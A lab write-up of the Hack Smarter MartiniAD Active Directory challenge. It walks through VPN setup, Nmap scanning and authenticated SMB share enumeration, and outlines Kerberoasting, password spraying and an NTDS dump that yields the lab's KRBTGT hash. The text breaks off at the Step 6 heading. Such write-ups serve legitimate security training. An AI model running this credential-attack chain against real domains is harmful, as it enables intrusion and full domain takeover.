# 🎄 Hack Smarter Christmas — Day 1 Lab Write-up

## Challenge Lab: MartiniAD (Easy) — Active Directory

### From SMB Enumeration to the KRBTGT Hash: Kerberoasting, Password Reuse & NTDS Dump

---

| Field | Details |
|---|---|
| **Author** | Muhammad Shafiq Goraya |
| **Platform** | Hack Smarter (hacksmarter.org) |
| **Event** | Hack Smarter Christmas |
| **Challenge** | Day 1 of the 25-Lab Christmas Challenge |
| **Lab** | Day 1 Lab — Challenge Lab: MartiniAD (Easy) |
| **Lab machine** | MartiniAD — `DC01.DRY.MARTINI.BARS` — `10.1.159.205` |
| **Date completed** | December 1, 2026 |
| **Document type** | Professional Cybersecurity Lab Write-up |
| **Technical level** | Beginner-friendly, with professional technical depth |
| **Attack machine** | Kali Linux (local user `goraya000`) |

> **⚠️ Legal & ethical note:** This lab was completed on a dedicated Hack Smarter training machine, in a private lab VPN, with authorisation from the platform. Every technique in this document was used against the lab target only (`10.1.159.205`). Never use these techniques against systems you do not own or do not have explicit, written permission to test.

> **Repository layout:** This `README.md` uses relative image links to the numbered files in [`screenshots/`](screenshots/). The source ZIP contained 13 PNG files; the byte-identical duplicate of the final screenshot was excluded, leaving 12 unique evidence images.

> **Lab data notice:** Usernames, passwords, and hashes shown below are artifacts from this intentionally vulnerable training lab. Do not reuse them in real environments.

> **📌 How this write-up was built:** Every step below comes from the author's own screenshots, taken during the lab in chronological order (17:20–17:24, 1 December 2026). Commands, IP addresses, usernames, ports and hashes are the values actually visible in those screenshots. Where a step is *not* visible in the screenshots, this document says so explicitly instead of guessing. General technical explanations are labelled as explanations — they are not presented as lab evidence.

---

## Table of Contents

- [1. Lab Overview](#1-lab-overview)
- [2. Challenge Information](#2-challenge-information)
- [3. Lab Objectives](#3-lab-objectives)
- [4. Technical Concepts and Prerequisites](#4-technical-concepts-and-prerequisites)
- [5. Lab Environment and Tools](#5-lab-environment-and-tools)
- [6. Methodology / Attack Workflow](#6-methodology--attack-workflow)
- [7. Detailed Step-by-Step Practical Walkthrough](#7-detailed-step-by-step-practical-walkthrough)
- [8. Important Findings and Evidence](#8-important-findings-and-evidence)
- [9. Troubleshooting and Failed Attempts](#9-troubleshooting-and-failed-attempts)
- [10. Final Result / Lab Completion](#10-final-result--lab-completion)
- [11. Key Takeaways and Lessons Learned](#11-key-takeaways-and-lessons-learned)
- [12. Technical Glossary](#12-technical-glossary)
- [13. Command Reference / Cheatsheet](#13-command-reference--cheatsheet)
- [14. References and Further Learning](#14-references-and-further-learning)
- [Appendix A — Screenshot Inventory](#appendix-a--screenshot-inventory)
- [Appendix B — Verification & Honesty Notes](#appendix-b--verification--honesty-notes)

---

## 1. Lab Overview

**MartiniAD** is an Easy-difficulty Active Directory (AD) challenge lab on Hack Smarter. The scenario is an **internal black-box penetration test**: the tester is given VPN access to a company network and nothing else — no credentials, no usernames, no map of the network. The target is a single machine, a Windows domain controller named `DC01` in the domain `DRY.MARTINI.BARS`.

> **Active Directory (AD)** is a Microsoft technology used by organisations to manage users, computers, groups and permissions in a centralised network. A **domain controller (DC)** is the server that holds the AD database. If an attacker compromises the DC, they effectively control the whole domain — every user account, every computer and every password hash.

The attack in this lab follows a classic Active Directory attack chain, and it is a chain worth learning because the same weaknesses appear in real corporate networks:

1. **Connect** to the lab over VPN.
2. **Find the target** and confirm it is reachable.
3. **Enumerate services** — find out what the machine offers (DNS, Kerberos, LDAP, SMB, RDP, WinRM).
4. **Enumerate SMB shares** with a low-privilege account and find what is readable — and writable.
5. **Attempt BloodHound collection** over LDAP — and learn what to do when it fails.
6. **Kerberoast** a service account — request its Kerberos ticket and crack it offline.
7. **Crack the ticket hash** with John the Ripper and the `rockyou.txt` wordlist.
8. **Validate the cracked password**, enumerate domain users, and **spray** the password across them.
9. **Exploit password reuse** — the same password opens a privileged account.
10. **Dump the NTDS database** and recover the **KRBTGT hash** — the "keys to the kingdom" of the domain.

The screenshot filenames show host-side capture times from **17:20:47 to 17:24:46**. The terminal logs use a different clock (for example, Nmap reports 15:09 and John reports 15:51), so this write-up does not infer a total elapsed lab duration from the screenshots. The Nmap scan itself reports **110.27 seconds**.

### What makes this lab a good teacher

| Lesson | Why it matters in real life |
|---|---|
| Lab context: guest/anonymous SMB access can leak information | Misconfigured shares are a common initial foothold in internal tests; the guest-share discovery itself is not shown in the screenshots. |
| Service accounts have crackable passwords | A service account password like `1dirtymartini` falls to a wordlist in 9 seconds. |
| Password reuse across accounts | One cracked password opened a second, far more powerful account. |
| The KRBTGT account is the crown jewel | Whoever holds its hash can forge Kerberos tickets for any user — including Domain Admin. |
| Tools fail, and that is normal | The BloodHound collection failed in this lab. Knowing *why* it failed matters more than the failure itself. |

---

## 2. Challenge Information

| Item | Details |
|---|---|
| **Platform** | Hack Smarter — `hacksmarter.org` |
| **Course page** | `hacksmarter.org/courses/8da0b008-7692-4c3f-a861-b7a02a536e7b/take` (as shown in the lab browser tab) |
| **Lab title** | Challenge Lab: MartiniAD (Easy) |
| **Difficulty** | Easy — listed by Hack Smarter as *"an Easy Active Directory challenge lab"* |
| **Target machine** | MartiniAD (`DC01`), IP `10.1.159.205` |
| **Target OS** | NetExec banner: Windows 11 / Server 2025, Build 26100, x64; exact Windows edition is not independently distinguished in the screenshots |
| **Domain** | `DRY.MARTINI.BARS` (NetBIOS name: `DRY`) |
| **Scenario** | An adult beverage company, "Martini Bars", recently had a corporate breach. Its compliance and risk team asked for a penetration test at one of its branch offices. The Hack Smarter team was authorised to perform an internal black-box pentest. The client provided VPN access to the internal network, but **no credentials**. |
| **Scope** | One in-scope target: `10.1.159.205` (`DC01.DRY.MARTINI.BARS`) |
| **VPN config** | `challenge_lab_martin.ovpn` (OpenVPN) |

> **🔎 Verification note:** The lab name, difficulty and Active Directory focus were verified against Hack Smarter's own course listing, which describes MartiniAD as *"an Easy Active Directory challenge lab"*. The event framing — *Hack Smarter Christmas, Day 1 of the 25-Lab Christmas Challenge, 1 December 2026* — is as scheduled by the author; the lab itself is the verified MartiniAD challenge lab.

### The lab page

When the lab was running, the Hack Smarter course page showed the machine card as **Running**, with the target IP `10.1.159.205`, **Power** and **Connect** controls, and a **VPN** button. The right-hand sidebar listed the lab sections: *MartiniAD, Community submissions, Author, Community Walkthroughs, Official Walkthrough, Objective, Initial Access, Open Ports* — and the first lab question, partly visible: *"What is the KRBTGT NT Ha…"* (the full question text is cut off in the screenshot; the objective is to recover the KRBTGT NT hash — see Section 3).

The page also showed **7 community walkthroughs**, including one by `0xB1rd` linking to `https://blog.wirehawksecurity.com/posts/martiniad/`. The walkthrough in this document was completed using the author's own commands, as shown in the screenshots; no community walkthrough was followed step-by-step here.

---

## 3. Lab Objectives

### Primary objective

> **Recover the KRBTGT NT hash from the domain controller.**

The lab question visible on the platform begins *"What is the KRBTGT NT Ha…"* — the KRBTGT NT hash is the answer the lab asks for.

> **KRBTGT** is a special, built-in account in every Active Directory domain. It is the account that the Kerberos Key Distribution Center (KDC) uses to sign all Kerberos tickets. If an attacker steals the KRBTGT password hash, they can forge a **Golden Ticket** — a Kerberos ticket that grants access as any user, including Domain Administrator, and that stays valid until the KRBTGT password is changed twice. That is why the KRBTGT hash is the final objective of this lab, and why protecting it is one of the highest priorities in real AD security.

### Supporting objectives (the steps that lead there)

1. Establish VPN connectivity to the lab network.
2. Confirm the target machine is online and reachable.
3. Identify the open ports and services on the target (service enumeration).
4. Enumerate SMB shares and identify readable/writable shares.
5. Collect Active Directory information (BloodHound) for attack-path mapping.
6. Obtain a crackable Kerberos ticket for a service account (Kerberoasting).
7. Crack the ticket offline and recover a plaintext password.
8. Validate the password, enumerate domain users, and test it against other accounts.
9. Use the privileged account to dump the AD database (NTDS) and extract the KRBTGT hash.

---

## 4. Technical Concepts and Prerequisites

This section explains every important term used in the walkthrough, in simple English, before you meet it in practice. If you already know a term, skip ahead.

### Active Directory (AD)

Active Directory is a Microsoft technology used by organisations to manage users, computers, groups and permissions in a centralised network. Instead of creating a separate login on every computer, the company creates users once in AD, and those users can log in anywhere in the network. The server that stores all of this is the **domain controller (DC)**.

### Domain Controller (DC)

The server that holds the AD database (called **NTDS.dit**). It answers login requests, checks passwords and hands out Kerberos tickets. In this lab the DC is `DC01`.

### Enumeration

Enumeration is the process of collecting detailed information about a target system, such as users, groups, services, shares and network resources. It is not "hacking in" — it is carefully asking the target what it is willing to tell you, and writing down everything it says. Almost every successful attack starts with thorough enumeration.

### SMB (Server Message Block)

SMB is the Windows file-sharing protocol. It runs on port **445** (and historically 139) and is how Windows computers share folders and printers. A **share** is a folder that a machine makes available over the network — for example `notes`, `SYSVOL` or `NETLOGON`. If a share allows **guest** access, anyone on the network can read it without a password.

### Kerberos

Kerberos is the authentication protocol used by Active Directory. When you log in, you receive a **Ticket-Granting Ticket (TGT)**. When you want to use a service, you exchange the TGT for a **Ticket-Granting Service (TGS)** ticket for that service. Tickets are encrypted with the password hash of the account that runs the service.

### Kerberoasting

Kerberoasting is an attack in which you ask the domain controller for a TGS ticket for a **service account** (an account that runs a service, such as a web or database service). The DC hands you the ticket, encrypted with that account's password hash. You then take the ticket **offline** and try to guess the password with a cracking tool. The DC never knows you are cracking it, so there is no lockout and no alarm — this is why Kerberoasting is so powerful, and why service accounts need long, random passwords.

### SPN (Service Principal Name)

An SPN is a label in Active Directory that ties a service to the account that runs it — for example, `HTTP/webserver` tied to a service account. Only accounts with an SPN can be Kerberoasted, because only they receive TGS tickets encrypted with their own password hash.

### BloodHound

BloodHound is a tool that maps Active Directory relationships — who can log in where, who is a member of which group, which accounts can reach Domain Admin, and by what path. It collects data with a collector, then draws a graph of attack paths. In this lab the collection was attempted with NetExec's built-in BloodHound module.

### Privilege Escalation

Privilege escalation means obtaining higher access permissions than the account currently has. In this lab we go from a standard user (`mprice`) → a service account (`ATHENA_SVC`) → a privileged account (`athena.t0`) that can dump the domain database.

### Password Spraying

Password spraying is trying **one password against many usernames**, instead of trying many passwords against one username. It works because it avoids account lockouts (each account is only tried once or twice) and because people reuse passwords. In this lab, one cracked password was sprayed across all enumerated domain users.

### Password Reuse

Password reuse is when the same password is used for more than one account. It is one of the most dangerous habits in IT: cracking one weak password can hand an attacker a completely different, much more powerful account — exactly what happens in this lab.

### NTDS.dit and DCSync

`NTDS.dit` is the Active Directory database file stored by a domain controller and contains directory data, including credential material. **DCSync** is one technique that abuses directory replication rights to request password hashes over the network. NetExec also supports NTDS retrieval methods such as DRSUAPI and VSS. The screenshot confirms that `nxc smb --ntds --user krbtgt` returned the KRBTGT hash, but it does not show which retrieval backend was used; therefore, this write-up describes the observed action as an **NTDS hash dump** rather than claiming a specific backend.

### NTLM Hash

An NTLM hash is the scrambled (hashed) form in which Windows stores passwords. It looks like a 32-character hexadecimal string, for example `22cbc290e07668629c8d0812662a9c51`. You cannot "reverse" a hash directly — but if the original password is weak, a cracking tool can guess it by hashing guesses until one matches.

### Golden Ticket

A forged Kerberos ticket made with the stolen KRBTGT hash. It can impersonate any user in the domain, including Domain Admin, and is very hard to detect. This is why the KRBTGT hash is the final objective of the lab.

### Prerequisites for following this lab

| You should know | Why |
|---|---|
| Basic Linux terminal use (`cd`, `ls`, running a command) | All work is done in a Kali Linux terminal. |
| What an IP address and a port are | The whole lab is addressed by IP (`10.1.159.205`) and ports (53, 88, 389, 445 …). |
| Basic networking (ping, DNS) | Used to confirm the target is reachable. |
| How to read command output | The findings *are* the output — every conclusion in this write-up comes from reading it. |

---

## 5. Lab Environment and Tools

### Attack machine (yours)

| Item | Details (from screenshots) |
|---|---|
| Operating system | Kali Linux — kernel `7.2.15-1kali1` (visible in the OpenVPN log: `DCO version: 7.2.15+ kali-amd64 #1 SMP PREEMPT_DYNAMIC Kali 7.2.15-1kali1 (2026-11-03)`) |
| Local user | `goraya000` (shell prompt `Goraya $`, home directory `/home/goraya000/`) |
| VPN | OpenVPN 2.7.8, OpenSSL 3.6.5, LZO 2.10 |
| VPN server | `98.82.56.204:1194` (UDP) |
| VPN tunnel | `tun0`, assigned address `10.200.128.34/16`, MTU 1200 |
| VPN config file | `challenge_lab_martin.ovpn` |

### Target machine (the lab)

| Item | Details (from screenshots) |
|---|---|
| Name | `DC01` — `DC01.DRY.MARTINI.BARS` |
| IP address | `10.1.159.205` |
| Domain | `DRY.MARTINI.BARS` (NetBIOS: `DRY`) |
| OS identification | NetExec reports Windows 11 / Server 2025, Build 26100, x64; Nmap reports Windows and product version `10.0.26100`. The screenshots do not identify the exact Windows edition. |
| Role | Domain controller (DNS, Kerberos, LDAP, SMB, RDP, WinRM all present) |
| RDP certificate | Subject `DC01.DRY.MARTINI.BARS`, valid 2026-11-30 → 2027-06-01 |

### Tools used (all visible in the screenshots)

| Tool | Version / detail | What it was used for |
|---|---|---|
| **OpenVPN** | 2.7.8 | Connecting to the Hack Smarter lab VPN |
| **ping** | system utility | Confirming the target is online and measuring latency |
| **Nmap** | 7.991 | Port scanning, service and version detection, default NSE scripts |
| **NetExec (nxc)** | — | SMB enumeration (`--shares`, `--users`), LDAP enumeration, Kerberoasting, BloodHound collection, password spraying, NTDS dump |
| **John the Ripper** | (OpenMP, 4 threads) | Cracking the Kerberos TGS hash offline |
| **rockyou.txt** | `/usr/share/wordlists/rockyou.txt` | Wordlist used for the offline crack |
| **BloodHound** | (via `nxc ldap --bloodhound`) | Attempted AD attack-path collection — **failed** (see Section 9) |

> **⏱️ A note on timestamps:** the tools inside the lab VM stamp their output 14:59–15:55 (for example, Nmap ran at `15:09 +0500` and John finished at `15:51`), while the screenshot files are stamped 17:20–17:24 on the host machine. The sequence in this write-up follows the **screenshot order**, which is the true order of the work.

---

## 6. Methodology / Attack Workflow

The lab was worked through the standard penetration-testing methodology: **reconnaissance → enumeration → exploitation → privilege escalation → post-exploitation**. The diagram below shows the *actual* path taken in this lab, including the step that failed.

```mermaid
flowchart TD
    A[Start: VPN Connection<br/>OpenVPN to Hack Smarter] --> B[Confirm Lab Machine<br/>MartiniAD Running<br/>10.1.159.205]
    B --> C[Connectivity Check<br/>ping -c 5<br/>5/5 replies, TTL 126]
    C --> D[Service Enumeration<br/>nmap -sV -sC<br/>13 open ports, DC identified]
    D --> E[SMB Enumeration<br/>nxc smb --shares as mprice<br/>notes share READ,WRITE]
    E --> F[BloodHound Collection<br/>nxc ldap --bloodhound<br/>FAILED: LDAPS reset]
    F --> G[Kerberoasting<br/>nxc ldap --kerberoasting<br/>ATHENA_SVC TGS hash]
    G --> H[Offline Cracking<br/>john + rockyou.txt<br/>Password: 1dirtymartini]
    H --> I[Validate & Enumerate<br/>ATHENA_SVC login OK<br/>6 domain users found]
    I --> J[Password Spray<br/>1dirtymartini vs user list<br/>Result unclear in screenshot]
    J --> K[Privilege Escalation<br/>athena.t0 login OK - Pwn3d!]
    K --> L[NTDS Dump<br/>nxc smb --ntds --user krbtgt<br/>KRBTGT hash recovered]
    L --> M[Objective Complete<br/>KRBTGT NT Hash:<br/>22cbc290e07668629c8d0812662a9c51]
```

> **How to read this diagram:** every box is a step that was actually performed, in the order shown. The BloodHound box is the only step that failed — and the lab was still completed, because Kerberoasting did not depend on it. That is an important lesson: a failed tool is not a failed lab, as long as you understand *why* it failed and have another path.

---

## 7. Detailed Step-by-Step Practical Walkthrough

Each step follows the same structure: **Objective → Concept → Command / Action → Command Breakdown → Expected Behavior → Observed Result → Technical Analysis → Next Step → Screenshot**.

---

### Step 1 — Connect to the Lab VPN

**Objective:** Join the Hack Smarter lab network so the target machine (`10.1.159.205`) becomes reachable. Without the VPN, the target IP does not exist from the attacker's network.

**Concept:** A **VPN (Virtual Private Network)** creates an encrypted tunnel between your machine and a remote network. Hack Smarter labs are not on the public internet — you download an **OpenVPN configuration file** (`.ovpn`), and OpenVPN uses it to build a tunnel interface (here, `tun0`) and give you an address inside the lab network. All traffic to the lab then flows through that tunnel.

**Command / Action:**

```bash
sudo openvpn --config challenge_lab_martin.ovpn
```

**Command Breakdown:**

| Part | Meaning |
|---|---|
| `sudo` | Run as administrator (root). OpenVPN needs this because it creates a network interface. |
| `openvpn` | The OpenVPN client program. |
| `--config challenge_lab_martin.ovpn` | Use this configuration file, which contains the VPN server address, certificates and settings for this lab. |

**Expected Behavior:** OpenVPN asks for the sudo password, connects to the VPN server, creates the `tun0` interface, assigns a lab IP address, and prints `Initialization Sequence Completed`.

**Observed Result:** Exactly that. The log shows:

- `OpenVPN 2.7.8 x86_64-pc-linux-gnu [SSL (OpenSSL)] [LZO] [LZ4] [EPOLL] [PKCS11] [MH/PKTINFO] [AEAD] [DCO]`
- Library versions: `OpenSSL 3.6.5 29 Sep 2026, LZO 2.10`
- `TCP/UDP: Preserving recently used remote address: [AF_INET]98.82.56.204:1194`
- `UDPv4 link remote: [AF_INET]98.82.56.204:1194`
- `Peer Connection Initiated with [AF_INET]98.82.56.204:1194`
- `tun0 opened`, `net_iface_mtu_set: mtu 1200 for tun0`
- `net_addr_v4_add: 10.200.128.34/16 dev tun0`
- `Initialization Sequence Completed`

One harmless warning also appeared: `DEPRECATED OPTION: --persist-key option ignored. Keys are now always persisted across restarts.` This is just OpenVPN telling you an old option in the config file is no longer needed — it does not affect the connection.

**Technical Analysis:** The tunnel is up and the attacker now has the lab address `10.200.128.34/16`. The VPN server is `98.82.56.204` on UDP port `1194` (the standard OpenVPN port). The `/16` address means the lab network is large (65,534 possible addresses). Nothing here is an attack — it is the authorised front door to the lab.

**Next Step:** Open the Hack Smarter course page and confirm the MartiniAD machine is actually running before scanning it.

**Screenshot:**

![OpenVPN connection to the Hack Smarter lab, showing the tunnel interface tun0 coming up with address 10.200.128.34 and Initialization Sequence Completed](screenshots/01-vpn-connection.png)

*Figure 1: OpenVPN connection to the Hack Smarter lab. The tunnel interface `tun0` comes up with address `10.200.128.34/16` and the log ends with `Initialization Sequence Completed` — the VPN is up.*

---

### Step 2 — Confirm the Lab Machine Is Running

**Objective:** Verify on the Hack Smarter platform that the MartiniAD machine is powered on and get its IP address.

**Concept:** Hack Smarter labs run as virtual machines on the platform. A machine must be in the **Running** state before you can reach it. The course page is also where the lab's sections live — *Objective, Initial Access, Open Ports* — and where the lab questions are asked. Checking the dashboard first avoids wasting time scanning a machine that is off.

**Command / Action:** Open the course page in the browser: `hacksmarter.org/courses/8da0b008-7692-4c3f-a861-b7a02a536e7b/take`.

**Expected Behavior:** The page shows the machine card with status **Running** and an IP address.

**Observed Result:** The page title reads **"Challenge Lab: MartiniAD (Easy) - MartiniAD"**. The machine card also shows the name **MartiniAD** and the status **Running**:

- Name: **MartiniAD** (as displayed on the platform card)
- Status: **Running**
- IP: **10.1.159.205**
- Buttons: **Power** and **Connect**, plus a **VPN** button at the top right

The sidebar lists the lab sections — *Community submissions, Author, Community Walkthroughs (Old Submissions), Official Walkthrough, Objective, Initial Access, Open Ports* — and the first question, partly visible: *"What is the KRBTGT NT Ha…"*.

Under **Community submissions** there are 7 walkthroughs, including `0xB1rd` (linking to `https://blog.wirehawksecurity.com/posts/martiniad/`), `0xb0b`, `0xF5`, `actual_Doraemon`, `Daniel Emmanuel Etim` and `pir4cy`.

**Technical Analysis:** The target is confirmed live at `10.1.159.205`. The question text already tells us the end goal: something about the **KRBTGT NT hash**. That single clue shapes the whole attack — everything from here on is about reaching a position where the KRBTGT hash can be read. The community walkthroughs exist, but this write-up follows the author's own commands (Steps 3–12 below).

**Next Step:** Check basic network connectivity to `10.1.159.205` with ping before running any scanner.

**Screenshot:**

![Hack Smarter course page showing Challenge Lab MartiniAD (Easy) with the machine Running at 10.1.159.205](screenshots/02-lab-target-running.png)

*Figure 2: Hack Smarter course page for Challenge Lab: MartiniAD (Easy). The machine is Running at `10.1.159.205`; the sidebar shows the lab sections and the first question about the KRBTGT NT hash.*

---

### Step 3 — Connectivity Check with Ping

**Objective:** Confirm the target responds on the network, and learn something about it from the replies.

**Concept:** **ping** sends small ICMP "echo request" packets to a target and waits for "echo reply" packets back. If replies come back, the machine is online and reachable through the VPN. The **TTL (Time To Live)** value in the reply can provide a rough clue about the target's operating system family: Windows hosts commonly start at TTL 128 and Linux hosts commonly start at 64, although these defaults can be changed and network hops reduce the value by 1.

**Command / Action:**

```bash
ping -c 5 10.1.159.205
```

**Command Breakdown:**

| Part | Meaning |
|---|---|
| `ping` | The ICMP connectivity-testing tool. |
| `-c 5` | Send exactly **5** packets, then stop (otherwise ping runs forever). |
| `10.1.159.205` | The target — the MartiniAD machine. |

**Expected Behavior:** 5 replies, 0% packet loss, and a TTL value that hints at the OS.

**Observed Result:**

```text
PING 10.1.159.205 (10.1.159.205) 56(84) bytes of data.
64 bytes from 10.1.159.205: icmp_seq=1 ttl=126 time=310 ms
64 bytes from 10.1.159.205: icmp_seq=2 ttl=126 time=701 ms
64 bytes from 10.1.159.205: icmp_seq=3 ttl=126 time=1166 ms
64 bytes from 10.1.159.205: icmp_seq=4 ttl=126 time=446 ms
64 bytes from 10.1.159.205: icmp_seq=5 ttl=126 time=1013 ms

--- 10.1.159.205 ping statistics ---
5 packets transmitted, 5 received, 0% packet loss, time 4024ms
rtt min/avg/max/mdev = 309.955/726.905/1165.500/324.847 ms, pipe 2
```

**Technical Analysis:** All 5 packets returned — **0% packet loss**, so the target is definitely up and the VPN routing works. The **TTL is 126**. That is consistent with a reply that started with a TTL of 128 and crossed two network hops, a pattern often associated with Windows. TTL is only a clue, not definitive OS identification; the later Nmap and NetExec output identifies the target as Windows-family. The round-trip times are high and uneven (310–1166 ms, average ~727 ms) — normal for a lab machine reached over a VPN, and a reminder that scans will be slower than on a local network. High latency is not a problem here; packet loss would have been.

**Next Step:** The host is up. Now find out *what it is running* — a full service scan with Nmap.

**Screenshot:**

![Ping test to 10.1.159.205 showing 5 replies, 0 percent packet loss, and TTL 126](screenshots/03-ping-connectivity.png)

*Figure 3: Ping to `10.1.159.205` — 5 packets sent, 5 received, 0% loss. TTL 126 is consistent with an initial TTL of 128 and two network hops, but TTL alone does not identify the OS.*

---

### Step 4 — Service Enumeration with Nmap

**Objective:** Discover every open port on the target and identify the services and versions running on them — the single most important reconnaissance step in the lab.

**Concept:** **Nmap** is the standard network scanner. `-sV` asks it to identify *what* is running on each open port (not just that it is open), and `-sC` runs its default set of **NSE (Nmap Scripting Engine)** scripts, which pull extra information such as certificates, domain names and security settings. The combination tells you whether you are looking at a web server, a domain controller, or something else entirely.

**Command / Action:**

```bash
nmap -sV -sC 10.1.159.205
```

**Command Breakdown:**

| Part | Meaning |
|---|---|
| `nmap` | The network scanner. |
| `-sV` | **Service/version detection** — probe each open port and guess the service and version. |
| `-sC` | Run the **default NSE scripts** (safe, informative scripts) against open ports. |
| `10.1.159.205` | The target. |

**Expected Behavior:** A list of open ports with services, plus script output (domain name, host name, certificate details). The scan takes a while on a high-latency VPN link.

**Observed Result:** Nmap 7.991, run at `2026-12-01 15:09 +0500`. Host is up (0.26s latency). **987 filtered TCP ports (no-response)** — the target silently drops most connection attempts. **13 open ports:**

| Port | Service | Version / detail |
|---|---|---|
| 53/tcp | domain | Simple DNS Plus |
| 88/tcp | kerberos-sec | Microsoft Windows Kerberos (server time: 2026-12-01 10:10:20Z) |
| 135/tcp | msrpc | Microsoft Windows RPC |
| 139/tcp | netbios-ssn | Microsoft Windows netbios-ssn |
| 389/tcp | ldap | Microsoft Windows Active Directory LDAP (Domain: **DRY.MARTINI.BARS**, Site: Default-First-Site-Name) |
| 445/tcp | microsoft-ds | (SMB) |
| 464/tcp | kpasswd5 | (Kerberos password change) |
| 593/tcp | ncacn_http | Microsoft Windows RPC over HTTP 1.0 |
| 636/tcp | tcpwrapped | (LDAPS — wrapped, see analysis) |
| 3268/tcp | ldap | Microsoft Windows Active Directory LDAP (Domain: DRY.MARTINI.BARS) |
| 3269/tcp | tcpwrapped | (Global Catalog over TLS — wrapped) |
| 3389/tcp | ms-wbt-server | (RDP) |
| 5985/tcp | http | Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP), header `Microsoft-HTTPAPI/2.0`, title `Not Found` |

Script output added the decisive details:

- **RDP info:** `Target_Name: DRY`, `NetBIOS_Domain_Name: DRY`, `NetBIOS_Computer_Name: DC01`, `DNS_Domain_Name: DRY.MARTINI.BARS`, `DNS_Computer_Name: DC01.DRY.MARTINI.BARS`, `Product_Version: 10.0.26100`, `System_Time: 2026-12-01T10:10:40+00:00`
- **SSL certificate (RDP):** Subject `commonName=DC01.DRY.MARTINI.BARS`, valid `2026-11-30T08:46:57` → `2027-06-01T08:46:57`
- **Service info:** `Host: DC01; OS: Windows; CPE: cpe:/o:microsoft:windows`
- **SMB security mode:** `3.1.1`, *message signing enabled but not required*
- **Clock skew:** mean −2s, deviation 0s, median −3s; SMB time `2026-12-01T10:10:40`
- One service on 3389 was unrecognised by fingerprint (a terminal-server cookie) — Nmap offered a fingerprint submission link; this is cosmetic and does not affect the lab.
- Scan duration: **110.27 seconds** for 1 host.

**Technical Analysis:** This output identifies the target beyond doubt: DNS (53) + Kerberos (88) + LDAP (389/636) + Global Catalog (3268/3269) + SMB (445) + RDP (3389) + WinRM (5985) is the textbook fingerprint of a **Windows domain controller**. The LDAP banner hands us the domain name (`DRY.MARTINI.BARS`) and the RDP certificate confirms the hostname (`DC01`). The product version is `10.0.26100`, while NetExec labels the target **Windows 11 / Server 2025 Build 26100**. The screenshots do not independently distinguish the exact Windows edition. Three details matter for the rest of the lab:

1. **Port 5985 (WinRM)** is open — a service account in the *Remote Management Users* group could get a remote shell here.
2. **Ports 636/3269 show `tcpwrapped`** — the TLS-wrapped LDAP ports do not behave like normal services to the scanner. Keep this in mind: it foreshadows the BloodHound failure in Step 6.
3. **SMB signing is "enabled but not required"** — NTLM relay-style attacks are not ruled out by this setting, though they are not needed in this lab.

The 987 filtered ports are also informative: the machine is not exposing a random web application or database — the attack surface is the domain controller itself.

**Next Step:** With SMB (445) confirmed and a domain name in hand, enumerate SMB shares. But first, note the gap below.

> **⚠️ Evidence gap — where did the `mprice` credentials come from?**
>
> From Step 5 onward, the screenshots show the account **`mprice`** with password **`*martini*`** already in use. **The screenshots do not show how these credentials were obtained.** No screenshot shows a guest login, a `notes` share listing, or a credential file being read.
>
> Public documentation of this lab records that guest SMB access to a non-standard **`notes`** share exposes a plaintext credentials file for `mprice`, and that this is the intended starting point (the lab brief says *"no credentials"* are provided). That is *external context, not evidence from these screenshots* — so this write-up does **not** present the `notes`-share step as something the author is shown doing. If you reproduce this lab, expect to find `mprice` / `*martini*` that way; in this write-up, the walkthrough honestly starts from the first *evidenced* use of the credentials in Step 5.

**Screenshot:**

![Nmap service scan of 10.1.159.205 showing open ports 53, 88, 135, 139, 389, 445, 464, 593, 636, 3268, 3269, 3389 and 5985, domain DRY.MARTINI.BARS and host DC01](screenshots/04-nmap-service-enumeration.png)

*Figure 4: Nmap `-sV -sC` scan of `10.1.159.205`. The open ports and the LDAP/RDP banners identify the target as domain controller `DC01` in domain `DRY.MARTINI.BARS` — 987 other ports are filtered.*

---

### Step 5 — SMB Share Enumeration as `mprice`

**Objective:** Log in to SMB with the low-privilege `mprice` account and list every shared folder on the DC, noting which ones are readable — and especially which are writable.

**Concept:** **NetExec** (`nxc`) is the modern successor to CrackMapExec — a Swiss-army knife for Active Directory testing. `nxc smb --shares` authenticates to the target over SMB and asks it to list its shares, along with the permissions the current user has on each. Shares are interesting because they often contain files, scripts or backups — and a **writable** share can sometimes be abused to plant files that other users or systems will run.

**Command / Action:**

```bash
sudo nxc smb 10.1.159.205 -u 'mprice' -p '*martini*' --shares
```

**Command Breakdown:**

| Part | Meaning |
|---|---|
| `sudo nxc smb` | Run NetExec's SMB module (sudo because NetExec writes logs and a database under the user's home). |
| `10.1.159.205` | The target DC. |
| `-u 'mprice'` | Username to authenticate with. |
| `-p '*martini*'` | Password. The quotes protect the `*` characters from shell expansion. |
| `--shares` | List the SMB shares and the current user's permissions on each. |

**Expected Behavior:** A successful login line, then a share list with permissions.

**Observed Result:**

```text
[*] Windows 11 / Server 2025 Build 26100 x64 (name:DC01)
    (domain:DRY.MARTINI.BARS) (signing:True) (SMBv1:None) (Null Auth:True)
[+] DRY.MARTINI.BARS\mprice:*martini*
[*] Enumerated shares
Share       Permissions     Remark
------      -----------     ------
ADMIN$                      Remote Admin
C$                          Default share
IPC$        READ            Remote IPC
NETLOGON    READ            Logon server share
notes       READ,WRITE
SYSVOL      READ            Logon server share
```

**Technical Analysis:** The login succeeded — `[+] DRY.MARTINI.BARS\mprice:*martini*` — so the `mprice` credentials are valid domain credentials. The share list is the standard set for a domain controller, with two things worth a closer look:

1. **`notes` — READ, WRITE.** This is not a standard Windows share; it is a custom share created for this lab, and the low-privilege user can both read *and write* to it. That is unusual and therefore interesting — in this lab's design it is where the starting credentials live (see the evidence-gap note in Step 4). The screenshots do not show the author reading or writing files in `notes`, so no further claim is made about it here.
2. **`Null Auth:True`** — NetExec reports that null authentication is available. This is a reason to test anonymous/guest access, but this screenshot shows an authenticated `mprice` session; it does not capture the earlier guest-share discovery or prove exactly how `mprice` credentials were obtained.
3. **`signing:True`, `SMBv1:None`** — SMB signing is on, and the ancient, insecure SMBv1 protocol is disabled. Good hygiene in two places, but neither stops the attack chain that follows, because the attack uses *valid credentials*, not a protocol flaw.
4. `ADMIN$` and `C$` appear with no permissions — `mprice` cannot use them. That is expected: they are administrative shares. Their presence matters later, because a *privileged* account will be able to use them.

**Next Step:** Now that we have valid credentials, map the domain with BloodHound to find a path to Domain Admin.

**Screenshot:**

![NetExec SMB share enumeration as mprice showing the notes share with READ and WRITE permissions](screenshots/05-smb-share-enumeration.png)

*Figure 5: SMB share enumeration as `mprice`. Login succeeds, and the custom `notes` share stands out with `READ,WRITE` permissions; `ADMIN$` and `C$` show no access for this user.*

---

### Step 6 — BloodHound Collection Attempt via LDAP ❌ FAILED

